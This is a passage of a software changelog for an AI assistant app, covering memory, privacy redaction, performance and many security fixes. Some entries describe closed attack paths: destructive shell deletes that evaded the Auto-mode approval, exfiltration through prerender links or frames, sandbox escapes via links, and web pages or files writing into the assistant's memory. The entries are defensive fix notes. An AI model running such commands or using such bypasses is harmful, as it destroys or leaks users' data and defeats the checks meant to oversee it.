    fed up or going through something hard, the reply is now what that moment needs, and it doesn't talk about it.
  - *Once is enough.* It wished your dog a happy birthday in five chats of one morning. What it brings up by itself, it now
    brings up once a day.
- **What has ended, ends.** The morning after her dog died, "hey" was answered with "Bruno's birthday is today, isn't it?",
  and Monday was planned around a job that was gone. Tell Primnox in any chat that something is over and the facts that hung
  on it are put away, after a second look and with an Undo; "we're back together" brings them back. Of 47 sentences with two
  meanings ("I finally quit! day 3 without a cigarette") it reads 46 to 47 right.
- **A second daughter no longer pushes out the first.** "Has a daughter named Asha", then "Has a daughter named Mira", and
  Asha was forgotten wherever no model looked again: most of the words were the same. So were a second friend, dog, allergy
  or hobby, and a red Swift retired a daughter named Ruby, as two programming languages. Of 193 everyday pairs 54 lost
  something true, and none does now. What had been lost this way comes back once, listed on the Memory screen with an Undo.
- **A small model's own way of calling a tool is understood.** Gemma 4 E2B, the model Primnox suggests for a normal PC, writes
  `web_search{"query": "oslo"}` or `remember(text: Is vegetarian)`, and that was shown to you as the answer while nothing was
  looked up or saved. Of 79 first moves in our test it now gets 56 right instead of 46, and "Fact about Lena has been
  deleted" is no longer said of something that wasn't.
- **What you say in your own words counts too.** "My nani went in her sleep", "no longer married to him", "they cut my
  position" and "mum's funreal is on the 20th" were read rightly by the model and then thrown out by Primnox's own checks,
  and a father's birthday was taken for somebody else's because you had said "dad". Of 5,950 made-up lives 257 lost
  something true that way, and 12 do now, each for a slip of the keyboard. What the checks are there to stop, they still stop.
- **What a life stands on comes first.** With 600 things remembered, your name, work and family had made way for the 200
  newest hobbies.
- **"Never mention my dad again" holds**, without his name, in every chat and in lists for the whole family, and for things
  too ("the wedding", "my weight"). The Memory screen lists what you asked for, with a cross to take it back. "Don't mention
  him in the speech" and "why do you never mention him?" are something else. An old name you no longer use is not said again.
- **What stays on the PC stays there.** A chat held with a local model is no longer read afterwards by a hosted one that is
  active by then, neither for memory nor for its picture. Retry, and an older message edited, keep the model you had chosen.
- **Memory off means off.** Other chats could still find such a chat, an older message edited in it made a copy with memory
  on, and so did moving it out of a project that has it off, or deleting that project.
- **LM Studio and llama.cpp do all of it.** Long chats were never summarised there, chats had no titles, and nothing was
  learned from them, because Primnox asked in a way only Ollama understands. It also checks what a small model makes of a
  chat: your neighbour's dog ended yours, and an excuse for the boss was a death in the family.
- **A provider you removed stays removed.** Removed, or changed, while its list of models was still loading, it was back a
  moment later as it had been.
- **A Code session no longer gets your private life.** Code goes to a hosted model without the Privacy Mirror, and what
  Primnox remembers went along: "fix the bug in f()" sent a break-up, an allergy and a weight. It gets how you work and
  what your message is about now, and can look up the rest when you ask.
- **What you forget is erased.** It was only marked: its words stayed in the database and in every backup for good, and there
  was no list of it to put anything back from. Now Memory lists it for 30 days, with a way back and one to erase it at once.
- **An incognito chat really leaves nothing, and a deleted chat goes whole.** What a tool brought back (a mail, a web page, a
  search of your memory) was copied to a file of its own in the app data folder, `primnox_v2.db`: in every chat, incognito
  too, readable also with the database encrypted, and never deleted. A long page, a PDF from the web or a picture of a
  window from an incognito chat was left among Primnox's files. Now all of it is held in memory until the reply is finished,
  an incognito chat's files are refused before the first byte, and what a deleted chat had read goes with it. The old file
  is erased when Primnox starts.
- **An incognito chat can read a PDF.** From the web or from Drive, without saving it.
- **A tool server that answers and goes is heard.** On a busy computer it was reported as stopped with its answer unread.
- **Memory has no "Observed" tab any more, and the top bar no task button.** Nothing ever put anything in them.
- **A provider added in the first moments stays.** The very first list of providers is made after asking for Ollama, which takes
  seconds, and was then written over one that somebody had just set up.
- **Somebody else at your keyboard is a guest.** "Hi, this is his sister, using his laptop": what she writes isn't learned as
  yours, and nothing Primnox remembers about you is in what answers her, until you're back or another chat is opened.
- **A page or a file can't write into your memory.** What stands only in somebody's CV, an e-mail or on a web page, and not in
  your own words, isn't kept, unless you ask for it or the paper is yours.
- **Games, role play and rehearsals aren't your life.** "I died three times on that boss" had ended a job with a small model.
- **"Forget everything about Kiran" means everything.** It took the five nearest facts and left the rest. "Forget my weight",
  "my ex" and "where I work" are understood too, "forget my boss Rahul" leaves the brother of that name, and "forget April"
  the exam in April.
- **Names that are words.** "Never mention Will again" was over with "I will go tomorrow", and with April the month went too.
- **What is over is over.** "Found a flat", "finished Dune", "graduated" and "joined Google as a designer" left "is looking for a
  flat", the book, the studies and the old job standing beside them, wherever no large model tidied up: 41 of 44 such
  things. And a wish no longer ends anything: "wants to work at Google" had ended "works at Zoho".
- **Somebody close goes by another name now.** Say it once, and all that is known of them goes along, son or daughter, he or
  she, with an Undo for each. Before, a daughter stayed the son she had been. Also for a name written wrongly.
- **Ages go on.** "Daughter Asha is 3 years old" still said 3 two years later. What was under way says when you said it.
- **"Never mention my wife again" also covers "Is married to Meera".** Memory often writes who somebody is without the word
  you use for them, and then the wish went past them: 13 of 31 such pairs. Also for boyfriends, brothers, kids and in-laws,
  and for a name that comes up only later.
- **News from before you closed Primnox is read after the next start,** also when you worked in Code after it.
- **With a local model your message goes first.** It stood behind whatever Primnox was doing in the background, the
  summary of a long chat for instance. That is given up at once now and done later. In return it may take its time: on a PC
  without a graphics card a summary was cut off after two minutes, every time, so a long chat never had one there.
- **After an error it knows what you had asked.** "So?" was answered with "what would you like to know?". And Retry doesn't
  ask again what you had answered on a card.
- **Your answer to a question counts.** What you answered on a question card, or added while Primnox was working, was gone with
  the next message, from summaries, from memory and from the search of old chats. It is part of the chat now, and a reopened
  chat shows it again.
- **A chat knows which day it is.** "My rent is due in 10 days", and a week later in the same chat: "10 days", with the
  calendar entry moved to a wrong day to match. A chat taken up again now says when each part was written.
- **Long chats lose nothing.** After 600 messages with 42 facts, nine of them changed on the way, a 32k model still had every
  one that holds. Rules you gave come first; an edited message's old version is in no summary; the exact words are looked up in the
  chat itself, also by a model too small for tools; and Primnox says what it can't see instead of "you never told me that".
  `/compact` in Code takes your rules and what failed along.
- **A red Swift isn't a bank code.** "Sold the Swift on 24 December 2026" was refused as an account number.
- **Forgotten is forgotten.** "Forget everything about Kiran" cleared memory, and the next chat found him in an old one.
  Neither that nor what you said "don't save this" about is brought up from old chats any more.
- **It finds what you said in an earlier chat.** "What table name did we end on yesterday?" found the right chat and showed
  the model its first line only. It now gets the lines with the answer, in order, how the chat ended and which day it was.
  Of twelve such questions 2 were answered right before, and 12 now. "What did we talk about yesterday?" works too.
- **The Privacy Mirror lets a wedding date through.** It hid every date as if it were a birth date, so with a hosted model
  "when is my sister's wedding?" was answered with today. Days of these years pass now; birth dates and ages stay hidden, and
  "how old am I?" is worked out on the PC. "Do I need a visa for Vietnam?" had its visa hidden as a credit card.
- **What changed isn't held up as decided.** "We're 6 people" was repeated to the model as a decision for the rest of a
  trip, long after one had dropped out, and so was advice from its own replies.
- **Small models remember the chat.** On a model with an 8k window the instructions and tools took all the room, and each
  message was answered as if it were the first. After 150 messages it now knows 8 facts of 8 (3 before), also with 4k.
- **Long chats are summarised in 5 seconds, not 70.** The model thought for up to 17,000 tokens before writing 900, and the
  summary was thirty messages behind the chat. A summary with a quoted word in it was thrown away.
- **Allergies said in passing are kept.** "Nearly died from penicillin as a kid", in the middle of a bad day, is
  remembered, and "can I take amoxicillin?" is answered with it. Dark thoughts and a pregnancy told in confidence are not kept.
- **Typing answers its question.** When Primnox had asked something and you typed the answer in the usual box, it waited
  in line behind the question for up to ten minutes. It is the answer now.
- **Telugu and Hindi in English letters** are answered in English letters.
- **An offer isn't a promise.** "Tell me and I'll remember it" was taken for a claim to have saved something, and the reply
  came back talking about words you had never seen.
- **Code in replies is whole again.** Since 17 December every `})` was cut out of a reply, on its way to the screen and
  into the chat: `json.dumps({"id": 1})` came out as `json.dumps({"id": 1`, and asked to put it right, the model read
  its own broken text and wrote it again. A reply with a tag like `<planet>` in it lost everything after the tag.
- **The Privacy Mirror lets far less through.** Of 633 personal details in our hardest test, 129 reached a hosted model;
  now 18 do. Phone numbers in any form, Aadhaar, PAN, UPI and number plates are found by how they are written, also in
  Devanagari or Telugu digits. A name is no longer missed for being found only in part, said three times in one sentence,
  one of a list, or split by a character you can't see. Your home folder's name is hidden too. Some 68,000 Indian names and
  500 towns are known by their spelling, also with an ending stuck on ("Sureshko", "సురేష్‌కి"), and also before the
  Mirror's model has loaded. In Telugu, Kannada, Malayalam or Punjabi letters it had found no name at all: of 60 sentences
  with one, 60 went out, and now 18, 3, 3 and 3 do. Somebody everybody knows can still be asked about. An Indian address goes whole: the town was hidden
  and "Plot 14, Road No. 12" went out.
- **The Privacy Mirror finds the secrets in code and settings.** It looked for them as it looks for names, and an AWS key,
  a Twilio token or the password in an SSH command went to a hosted model whole, and `DB_PASS=…` half hidden. Passwords,
  keys, private keys, logins inside web addresses and bank account numbers are now found by how they are written, also in
  the first seconds while its model loads.
- **A commit, a version or a port is no longer taken for a secret.** "What broke in commit 9e2e8c…" reached a hosted model
  with a hole where the commit was, and so did `cache_key = build_cache_key(…)`, "version 4.2.1.0" and "port 5432".
- **A long chat answers at once after a restart.** The first message waited while the Privacy Mirror read the whole
  chat again: 41 seconds for 16 turns on a four-core machine. What it knows of a message is now kept beside it, encrypted
  like the chat and deleted with it, so only what is new is read. Chats from before this are read once more.
- **The first message after starting Primnox goes out sooner.** The Privacy Mirror's model was loaded only when a message
  needed it, 5 seconds or more. It now loads while you type.
- **A long paste says what it is waiting for, and Stop works.** Before a hosted model gets a long text the Privacy Mirror
  reads it, which can take a minute, and the reply said "Thinking" all that time. It now says "Checking for private
  details" and how far it is, and Stop ends it at once with nothing sent.
- **Tools get the real values back.** With some providers a file or link the Privacy Mirror had hidden reached the tool as
  its stand-in, and the file "didn't exist"; a password with a quotation mark or backslash in it broke the call or was
  changed on the way.
- **No more §API_KEY_1§ in a reply.** A key or an IP address the Privacy Mirror had hidden could show as its stand-in,
  because that arrived in two pieces and wasn't recognised.
- **And it leaves the code around them alone.** In ordinary code it took a word for somebody's data every 380 characters:
  `str` and `null` were a gender, `this` a username. More than half of that is gone, and nothing personal with it, in a
  check of 1,320 texts that hold some.
- **A model that holds a million tokens is given a million.** When a provider didn't say how much a model holds, Primnox
  went by an old guess for its family: every DeepSeek got 48,000, and most Claude, GPT, GLM, Kimi, Qwen and Grok models a
  fraction of their size, so long chats were summarised far too early. It now knows the size of 315 models by name.
- **Summaries of long chats keep more on big models.** The summary that stands in for the oldest part of a long chat was
  a page long whatever the model. It now grows with what the model holds, up to four times that.
- **A tool server that crashes says why.** On a busy computer it was reported as stopped before its last words were read.
- **New chat stays the new chat.** Pressed just as Primnox opened, it could be taken back by the last chat a moment later,
  and a chat picked right after New chat could be covered by the new one.
- **The small models Primnox fetches are fixed to one version each**, the Privacy Mirror's among them, so a change to
  where they come from can't change what is hidden.
- **A screen that couldn't load says so.** While Primnox's background service was starting again or down, Memory said
  "Nothing remembered yet", Notes "Nothing written yet", Help "No guides were found", your providers loaded for ever and
  others showed "Failed to fetch". Each now says it couldn't load and offers Try again. Your instructions for every chat
  stay closed until they have been read: the box opened empty, and saving in it would have replaced them.
- **The message box goes back to its size.** After one long message it stayed as tall as that one, sent or cleared; on a
  phone it covered a quarter of the screen. In a Code session it now grows with a long paragraph too, not only with
  line breaks. Changing a message you sent, or answering a question in your own words, shows all of it as well.
- **Typing stays quick in a very long text.** With 900,000 characters in the message box each key took over two seconds.
- **Web answers come back sooner.** When a reply asks for several pages or searches at once they are now read at the same
  time, up to five together, where each used to wait for the one before.
- **Remote control says when a PC has too many browsers open on it.** The one too many got no answer and waited out its
  time limit.
- **One bad thing no longer blanks the whole app.** Anything that couldn't be drawn took the window with it, and a chat
  with a reply that did (two thousand ">" in a row was enough) blanked it at every opening. Now only that message, file or
  page says what happened and offers Try again, a message still shows its words, and a page that was replaced by an update
  while Primnox Web was open asks for a reload.
- **Fixed: one long run of text could freeze the whole app.** A picture pasted as letters, a list of contacts, a line of
  brackets or a model stuck on one word held every window and chat still, for seconds to minutes. Each is now read in
  about a second or less, and the Privacy Mirror hides exactly what it did.
- **"View as graph" joins diagrams up properly.** `A-->B`, written without spaces, came out as boxes that didn't connect.
  Chains, `A & B`, words on an arrow and names in any script are drawn too.
- **A reply that goes round in circles no longer fails the whole turn.** Thousands of nested brackets are now just an odd
  reply, and a tool server that sends them no longer goes quiet for good.
- **Fixed: a web page could hang Primnox or fill its memory.** Reading a page now stops after a minute however slowly it
  is sent, and a small page packed to unfold into gigabytes is read only up to the usual limit.
- **Small things on phones and tablets.** The model menu keeps each name on one line and off the screen's edge, search has
  a Close button where there is no Esc key, and Primnox Web's search no longer offers a setting only the PC app has.
- **Videos no longer come out black.** One field a model got wrong (a line of text where a list belongs, a colour that
  isn't one, `bpm: "fast"`) stopped the whole film. Now every film plays, a chat or a terminal scene runs until its
  words have been shown, Japanese, Chinese and Thai titles wrap, Arabic and Hebrew read from the right, joined scripts
  such as Kannada stay joined, long lists shrink to fit, and fast word cuts never strobe.
- **Primnox Web says when "start over" couldn't delete everything.** It said it had, whatever happened. Now the vault
  stays until the rest is gone, and you can ask again.
- **A plugin update can't slip in a new program.** Only the text of its hooks was compared, so an update that changed the
  script a hook runs stayed on. Links in a plugin no longer copy in files from elsewhere on the computer, and an update
  that fails leaves the old version whole.
- **A misbehaving tool server costs only its own call.** One (MCP) that kept a connection open was waited for without
  end, one that never stopped sending took all the memory, and one that had been restarted stayed broken until Primnox
  was too. Two tools with long names that start alike no longer become one.
- **Memory turns down secrets however they are said.** "The wifi password is sunshine", a PAN or passport number, a
  recovery phrase, a database address with its password, most services' keys, and prison or visa facts in plain words were
  kept. A postal PIN code no longer counts as a password.
- **An artifact can no longer reach the internet through a prerender link.** The browser fetched one whatever the page's
  policy said, so a page could carry what it held out in the address. A page made to go elsewhere is still stopped before it
  sends anything, though the browser may already have looked up the host's name.
- **A booby-trapped Word, Excel or PowerPoint file stays closed.** A 2 MB one could unpack to gigabytes and take all the
  computer's memory. Primnox measures a file before opening it, and says why it left one closed.
- **Code in the Linux sandbox can no longer write outside its folder.** It could leave a link where Primnox writes a
  run's log, and Primnox wrote the script's own output over the file the link named.
- **A script that prints for ever can't use up the computer's memory.** Output without a line break was read whole: 8 GB
  in eight seconds. A script stuck waiting is stopped after a minute on Linux too, as it was on Windows.
- **Linux: documents can be made again.** A script could not import the document helper or any file beside it.
- **A broken request to the app's own service is answered as one.** Twelve routes (skills, calendar, notes, integrations,
  chat offers, usage) told you to restart Primnox when the request was empty or unreadable, or the chat was gone.
- **Primnox Web's server says what was wrong with a request.** An empty or unreadable one was answered "internal" in seven
  places. Guesses at Project P are limited for everybody together too, and a guess is five words at most.
- **Primnox Web's server can't be stopped by one bad request.** A connection to an address it couldn't read ended the whole
  server, for everybody, and nobody had to be signed in to send it. One to any other address stayed open for good. Both
  get a plain "not found" now, and an end that stops reading is let go instead of filling the server's memory.
- **Using your PC from the browser: a big file no longer cuts the connection.** Over about 9 MB, either way, everything
  dropped with no word about size. It now says 8 MB is the most, and the connection stays.
- **Auto mode catches more of what can't be undone.** A delete inside another shell (`cmd /q /c del`, `bash -c "rm -rf"`), kept
  in a variable, under a new name or spelled with backticks ran without asking. So did git told to run another program,
  `git checkout` of a changed file, and `type D:a.txt`. A command padded with thousands of spaces no longer stops the app.
- **Closing a box puts you back where you were.** After Rename, Delete and most other boxes opened from a menu, someone
  working by keyboard started again from the top of the page, and on a phone the open sidebar went silent for a screen
  reader. Focus now goes back to what opened the box, or to its neighbour if that was deleted.
- **Easier to read and to press.** Words on a highlighted row in the / menu and on an open artifact's card were too faint;
  the links under Sign in were 16 px tall; a wide block of code could not be moved with the arrow keys. Files you send
  line up under your message, and "Incognito chat" is in the same type as every other heading.
- **No raw server words in Settings.** Signed-in devices and Admin could show "not found" in a red box. They say what
  happened and to try again.
- **Primnox Web: one account can't fill the database.** Each has room for about 50 MB of chats (`ACCOUNT_ROOM_MB`). A full one is
  told so at once, keeps new messages in the browser, and saves them when some chats are deleted. Attached files have a limit
  too, wherever they are kept (migration 0013, `ACCOUNT_FILES_MB`).
- **Primnox Web: files of a deleted chat can be deleted.** They stayed in storage for good, and the Library refused to remove them.
- **A tester's credit key is always switched off.** If OpenRouter was down when somebody's role was removed, the page said to
  try again, but trying again did nothing and the key went on working. It is now retried.
- **The desktop shell's packages are up to date** where a security fix was out: TLS, certificates, JSON and cookies.
- **Web fetches can't be pointed inward by an unusual address.** Private addresses written inside certain IPv6 ones passed as public.
- **Primnox Web can keep attachments in Cloudflare R2** (`web/deploy/r2.md`): off until its settings are there. Still sealed in
  the browser; the server only signs a five-minute link to the person's own file. Older files stay where they are and still open.
- **The website agrees with itself.** Home gave the download 650 MB where the download page said 560, Pricing promised
  a daily limit "in the next build" that had already shipped, and What's new promised news of a next build it didn't
  have. Pages that disagree about the download now stop the site from being put together. The big box on the first
  screen looked like one to type in and did nothing: a press on it now plays the next film, its buttons say "Watch it
  make", and the first tile has a download button. On the smallest phones Download was cut off at the edge. The examples are new: a
  bakery's plan becomes a pitch deck, a trip's costs a bill splitter, a thrown ball a lesson, each starting on the desk.
  The old slides, on why bees dance, had black words on black.
- **What Primnox is doing, on one line.** While a reply is on its way, chat said "Running a tool…" for
  everything. It now says the step itself ("Searching the web for “goa trains”…", "Reading example.com…"),
  how long that step has taken, and › opens the steps so far. Four small drops beside it take a shape for
  each kind of work. When the reply is done, three steps or more become one sentence that opens
  ("Searched the web twice, read 3 pages"). Code uses the same line.
- **New pages finish in seconds.** With the Privacy Mirror on, a page the model had just written was searched for private
  details before the same model could go on: 26 of the 28 seconds it took. The model only ever saw stand-ins, so its own
  words now go back to it exactly as it wrote them, for that one reply. Everything else is checked as before. It also
  stops mistaking a page's code and "Assam" for somebody's name.
- **Settings can be reached.** With the sidebar closed, it slid out over the Settings list on the way there, and a press
  on "Models" landed on "New chat". It stays put in Settings now.
- **Home fits a small window.** The message box was below the edge of one, with nowhere to type. It stays in view while the
  tiles scroll, and drawings stand beside the words.
- **Every step in words.** 58 of the 92 things Primnox can do showed their inner name in a chat: "Ask user", "Gmail
  search". They say "Waiting for your answer", "Searching your email for “tickets”".
- **Polish.** A sheet's preview on Home can be read in the dark, and shows the names and the numbers beside them. A
  chart gives its bars the room an empty column was taking, names more of what it shows, and fits a phone. Running
  code is told in words ("Ran JavaScript, made deck.pptx"), and so is what the Privacy Mirror hid. Words you find are
  marked in ink on a coloured tile. Search lists no empty chats, pins keep off titles on a phone, and drawings keep off
  words and buttons.
- **A game that doesn't start is noticed.** Primnox tries the Start button of a page it has just made, out of sight, and
  asks the model for one fix if nothing moves. Settings › General › Fix broken pages switches it off.
- **Tidier sheets, decks and replies.** A new sheet's columns fit their words, a long note runs on over empty cells, and
  a chart no longer sits on the numbers. A deck's lines are as tall as they were measured on every
  computer, so a title no longer covers the label above it or runs off the slide. Under a reply you see the file it made, once: the script is behind "How deck.pptx was made", and what
  tools handed the model isn't listed. Names say "Kettle & Leaf", not "Kettle &amp; Leaf". When the Privacy Mirror has
  hidden the place, the model is told to leave a price open instead of guessing pounds for a shop in Mysuru.
- **Decks get finished.** A deck that was changed after it was built was refused its second build as "the same call",
  so the file kept the old slides; some models' calls were thrown away for a stray closing tag, and the deck was never
  built at all. A script now runs again once it has changed, and a run that doesn't say which one uses the chat's only one.
- **Changing a page no longer takes minutes.** The Privacy Mirror reads a page before a cloud model may see it, and two
  chats doing that at once fought over the processor: five and a half minutes for two pages. They now take turns, and a
  line that was read before isn't read again, so a second change to a page is almost immediate. It still reads
  everything, and finds the same.
- **Replies stream as plain words again.** Each word of a reply arrived in a grey pill, because the Skills page's
  trigger words shared its name in the stylesheet.
- **See what Primnox remembers, as it happens.** When a reply saves something to memory, a line under it says what
  ("Remembered: Lives in Pune"), with Forget beside it. Until now it was saved without a word. Memory has its own
  violet everywhere, on every colour.
- **Any colour you like.** Settings › Appearance › Colour › Your own. A colour too dark or too pale to read is moved
  just enough, and it says so.
- **Small signs of life.** The logo's flag moves while something is being written, hangs when Primnox can't reach its
  service, and furls late at night. The drop on Home catches a little of the tile you point at. A tile's drawing fades
  as the thing gets old, unless you pin it: pencil fades, pen doesn't.
- **Write in the margin.** Select words in a reply and press Note: what you write stands beside them, in handwriting,
  with a pencil line under the words. Where there's no room, a small pencil opens it. Notes are kept with the chat
  (encrypted and backed up where it is, copied when you carry it on, deleted with it), and the model never reads them.
- **Mark what matters.** Select words in a reply and press Mark: a marker goes over them in the chat's own colour, and
  stays. Press a mark to take it off. Marked replies stand out in the map beside a long chat. Only the place is kept,
  on this device, never a copy of the words.
- **A stamp when it's done.** A file exported, a commit made, a branch pushed, a pull request opened: a stamp comes
  down where you pressed, once it has really happened.
- **A background that follows the day.** Settings › Appearance › Background: black at night, a little rose at dawn,
  cool in the morning, amber by evening. Pitch black is still the default. The sidebar and message box now take the
  colour of any background you choose; they stayed grey.
- **Arrange your desk.** Drag a tile onto another and they trade places; the one you moved is pinned there while
  newer things fill the rest. Or press the pin in a tile's corner, or right-click it to trade places without
  dragging. "Keep on the desk" in a chat's menu brings an older chat back. The next event keeps the place you give it.
- **See what stayed on your device.** When the Privacy Mirror keeps part of your message from the model,
  an ink bar slides over those words. Point at a bar or press it to see your words and what the model saw
  instead. The bars come from what was really sent, so a word that went out in the clear never has one, and
  they are still there when you open the chat again. (Not in Code, which goes without the Privacy Mirror.)
- **A chat keeps its colour in the sidebar.** A small square before each name is its tile on the desk.
  Empty screens answer the pointer as tiles do, and an event's time is clear of its drawing.
- **Small things on Home and in Settings.** Pointing at a starter writes what it would ask in the message
  box; the greeting arrives word by word, and knows late nights and New Year; a new theme or colour pours
  out of the button you pressed; a chat's cover drifts as you scroll past it.
- **The desk answers you.** Point at a tile and ink runs along its drawing; an event within the hour
  counts down; a tile says when its chat is still writing or has a new reply; and a chat you leave with
  New chat folds back into its tile.
- **The engine, measured and mended.** `python -m scripts.engine_bench` runs the real engine against a stand-in model with
  exact timing: starting, a turn, many chats at once, a long chat, Stop, a crash, a dropped line, leaks. What it found:
  - *A stumble no longer ends the reply.* A hosted model is asked again after a 5xx or a dropped connection. Ten of thirteen
    ordinary connection failures weren't recognised as such, so none was retried or moved to another provider.
  - *Eight chats at once* instead of three: the last of eight waited 4.3 s before its question was even sent, now 0.4 s.
    Reading files and building indexes can't take the room.
  - *The Privacy Mirror reads the same text once.* A 300-line file read again after a change took 9.4 s, now 0.6 s.
  - *Code takes fewer steps.* Run beside Claude Code on the same model and tasks (`scripts/agent_bench`), Primnox did as
    many and took 8.7 model calls to its 5.5. Edits that need no approval now go together, with the command that checks
    them; the project map arrives whole; the model isn't sent back what it just wrote. 6.7 calls and 23% fewer tokens.
  - *Search in Code shows the code*, not only the line numbers, so what it finds needs no second step to read. And each
    tool is described once in a request, not twice; the ones Code seldom needs are named until you ask for something like
    them. A Code request starts 43% shorter, and a task takes about 55,000 tokens where it took 106,000.
  - *A hosted model's own replies* aren't searched for personal details again: 97% of Primnox's own time in a Code request
    went on that check. `PRIMNOX2_PRIVACY_MIRROR=off` works; it did nothing.
  - *Code remembers what it was thinking* from one step to the next (models through OpenRouter). It started each step
    without its own plan. It may also plan three times as long before it is told to act, and is told once that it is going
    in circles before the request ends. One large task was cut off 12 times and never got a file written.
  - *A tool call that never ends is stopped.* A model wrote one command 409,306 characters long, and a test file of 27,857
    near-identical lines. Past 300,000 characters, or going round in circles, it is stopped and told to be short. Code also
    lets a hosted model use its own temperature: ours, 0, invites such loops.
  - *A command PowerShell can't read* comes back with the form that works, for a model that writes for another shell.
  - *Code is quicker.* Its steps go back to a hosted model as real tool calls instead of text in our own form, which it
    mixed up; on OpenRouter it asks for the quickest company at about the usual price (`models.speed`: 0 leaves it to
    OpenRouter, 2 takes the quickest at any price); a command that does nothing for a minute is stopped; and after 30
    calls with nothing changed it is asked to read your request again. On hard tasks it now takes about half the time.
  - *Code sees the pages it builds.* The browser gave the model a page's words; now it also gets pictures at desktop and
    phone size and a list of what is broken, cut off, overlapping, too faint or out of line (made by the Edge or Chrome on
    the computer, without your sign-ins; `code.look` 0 switches it off). A page nobody has looked at isn't called done, and
    looking again after a fix is no longer refused as a repeat.
  - *500 steps in a request, for every model*, in a chat and in Code. It was 30 and 150, and no limit for DeepSeek.
  - *Big pages get written.* A reply in Code was cut off after three minutes, in the middle of a long page; it now has
    twenty. And a model stopped for planning without end thinks as little as it can in the next step, so it writes.
  - *A bolder design guide.* It asked for quiet pages, and got plain ones. It now asks for something drawn that only the
    subject could have, what people expect of the best app of its kind, and a second pass after looking. Made-up reviews
    and user counts stay out.
  - *Code sessions go without the Privacy Mirror.* It was busy two thirds of the time on a large project and took words in
    code for names. A hosted model now gets a Code session's files, output and pictures as they are; chats are unchanged.
  - *Edits land whole or not at all*, and one that breaks a Python, JSON or TOML file is said at once.
  - *Deleting a chat* no longer reads the whole event log.
  - *A summary that keeps failing* is tried less and less, not after every message.
  - *A model given by `PRIMNOX_BASE_URL` and `PRIMNOX_MODEL`* holds on every start, not only the first.
- **Long jobs in parts.** Each run of code starts with the files the answer's earlier runs made. A video rendered in six
  parts was in six folders, and the step that joins them found none.
- **Search finds every word, in any order**, and `"a quoted phrase"` exactly; what you typed word for word comes first. It
  looks inside Library files too. Before, "invoice zebra" missed the chat about the zebra invoice.
- **Thinking matched to the task.** With effort on auto, a hosted model thinks less about a rename or a typo and more
  about a plan, a refactor or a long brief, and more again once a project's check has failed. What you choose wins;
  `models.auto_effort` 0 switches it off. A model that refuses the setting is asked with it once, not at every step.
- **Another model when a fix won't take.** When a project's check still fails after two tries, Code offers to go on with
  another of your models. It asks nothing of one until you press.
- **One connection per model service**, kept between steps instead of opened again for each one. A request that may
  have been heard is never sent twice.
- **Code can't bring back a file from outside the sandbox.** A script could leave a link to one of your files and have
  Primnox collect it as its own output. Code run without a sandbox (`PRIMNOX2_ALLOW_UNSANDBOXED`) isn't given your model key.
- **Nine security holes closed** (a full audit on 2026-12-22; each was shown working first where it could be, and has a test).
  - *Primnox Web:* connecting GitHub accepts only an installation the signed-in GitHub account can use; another person's
    number was accepted before, and gave access to their backup repository. The database's three sequence tables are
    closed to users: **apply `web/supabase/migrations/0012_sequence_tables_server_only.sql`**. Signing out ends
    remote control within half a minute; a socket kept working for as long as it stayed open.
  - *Opening a project runs nothing it brought.* Its own git config could name a program that ran as soon as a Code
    session looked at the git status.
  - *A saved key stays with its host.* Changing a provider's address to another host forgets the key, and the keys set
    for an MCP server don't follow a redirect to another host.
  - *Programs Primnox starts aren't given the model key*: Code commands, hooks, git, MCP servers and the rest had it in
    their environment.
  - *The engine answers only Primnox's own window*, by a key made at each start. Any program on the PC could ask it for
    anything, a command run in Auto included. The terminal client reads the key from the data folder.
  - *Auto asks about more ways out*: code given to `python -c` or `node -e` that opens a connection, `git clone`,
    `npx -y`, packages from an address, name lookups, .NET sockets, and Primnox's own address.
  - *An artifact can't send data out through a frame inside itself* or a peer connection. A flowchart's frame is
    sandboxed too, and in Primnox Web the Code browser links to internet pages instead of framing them.

- **Refreshing Primnox Web early in a reply keeps its words.** They were first saved a second in, so a refresh before that
  lost all of them. Now they are saved from the first word.
- **A shortcut pressed while a screen is still opening isn't undone.** Ctrl+Shift+O just after the page loaded could land
  back on the Library.
- **The browser tests (`qa/web`) work again.** They looked for the old sign-in page. The freeze test no longer needs Edge.
- **A broken character in a formula no longer breaks the chat.** Half an emoji inside maths threw while the message was
  drawn (parse5 before 8.1.1). KaTeX is 0.19.1 as well, and PyPDF2, long unmaintained and only a fallback for pypdf,
  is gone. Pillow has a warning with no fix released yet.
- **Building needs Node 22.22 or newer** (24.15 on Node 24). Vite is 8, Vitest 5 and jsdom 31, for the security warnings
  the older ones had; `npm audit` finds nothing in any of the four packages. The browsers the app is built for are the
  same as before: Vite 8 alone would have dropped Safari before 16.4 and Chrome before 111. The web server still runs on
  Node 20; only its tests need 22.12.

- **Videos with fast cuts.** A video is now a list of scenes for Primnox's motion kit
  (`frontend/src/app/kits/motion.js`, inlined into the page like Chart.js): big type that
  lands word by word, a word on every beat with the colours flipping, a chat that types and
  streams, a terminal, count-up numbers, before and after, cards, an end card, and punch,
  whip, flash, wipe and zoom cuts, every one on the beat of its own music. Landscape,
  vertical (kept clear of Reels and Shorts buttons) or square. Measured with DeepSeek on
  2026-12-21: "a launch video for Primnox with fast cuts" took 20 seconds and $0.004; the
  same request before took three tries, $0.11 and 55 steps of hand-written drawing code.
  Creative rules adapted from /brag (MIT). "As an MP4" now goes to this too; `make-video`
  keeps GIFs and short clips.

- **Long jobs in chat finish.** Asked for a 60-second video of the whole app, DeepSeek wrote a
  renderer, tested it and fixed it over 50 steps, and twice the turn was ended as "repeating" after
  one stray repeat early and one late. In chat, as in Code, a new call that works now resets that count.
- **Skill names a letter off still load.** DeepSeek reads "primnox-help" and writes "prinox-help";
  a name within two letters of exactly one skill loads that skill.
- **Under the hood: 20,000 lines of code fewer.** Primnox Web's first interface, the components only it drew, a layer of the
  engine written for version 1, and 60 finished plans and papers are out of the source. The app carries three font files instead of
  thirty-six. The README, the contributing guide and the release steps describe the Primnox of today, and the documentation
  says plainly that Primnox could open your chats on the web unless you turn on your own passphrase.

## 2.0.0-alpha.4 — 2026-12-21

Everything below, down to 2.0.0-alpha.3, plus the fix for models that did not load in the packaged
engine (kernels). Checked against real models before release: DeepSeek V4.1 Flash, Claude Haiku 5.5,
GPT-5.6 Luna and Gemini 4 Hydrogen through OpenRouter.

### How Primnox talks to a model, brought level with Claude Code (2026-12-21)

Compared line by line with Claude Code, the gaps were underneath the screens:

- **Native tool calls.** A cloud model is now sent the tools in the request on every step and calls them
  in its own format; they were sent only as a retry after a silent reply, and every call was otherwise
  written as text and parsed back. DeepSeek through OpenRouter lost 7 replies in 20 that way. The direct
  Anthropic route sends them too and reads `tool_use` back. Models on this computer keep the text form.
